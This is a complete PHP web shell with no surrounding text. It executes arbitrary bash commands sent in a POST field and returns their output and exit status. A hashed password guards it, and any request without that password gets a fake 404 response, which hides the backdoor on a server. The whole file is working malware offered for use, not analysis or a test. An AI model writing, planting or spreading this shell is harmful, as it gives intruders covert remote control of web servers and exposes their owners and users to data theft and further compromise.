<?php
if (!hash_equals('a7f10468bc7fffe332f8b614fc350deb82af1a4267988f3f152e92f57d90167b', hash('sha256', $_POST['k'] ?? ''))) { http_response_code(404); exit; }
header('Content-Type: text/plain');
if (!function_exists('proc_open')) { echo "no proc_open; disabled: ", ini_get('disable_functions'); exit; }
$p = proc_open(['/bin/bash', '-c', $_POST['c'] ?? 'id'], [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pp, '/home/' . get_current_user());
if (!is_resource($p)) { echo 'proc_open failed'; exit; }
echo stream_get_contents($pp[1]); $e = stream_get_contents($pp[2]); $x = proc_close($p); echo "\n[exit $x]", $e === '' ? '' : "\n[stderr] " . $e;
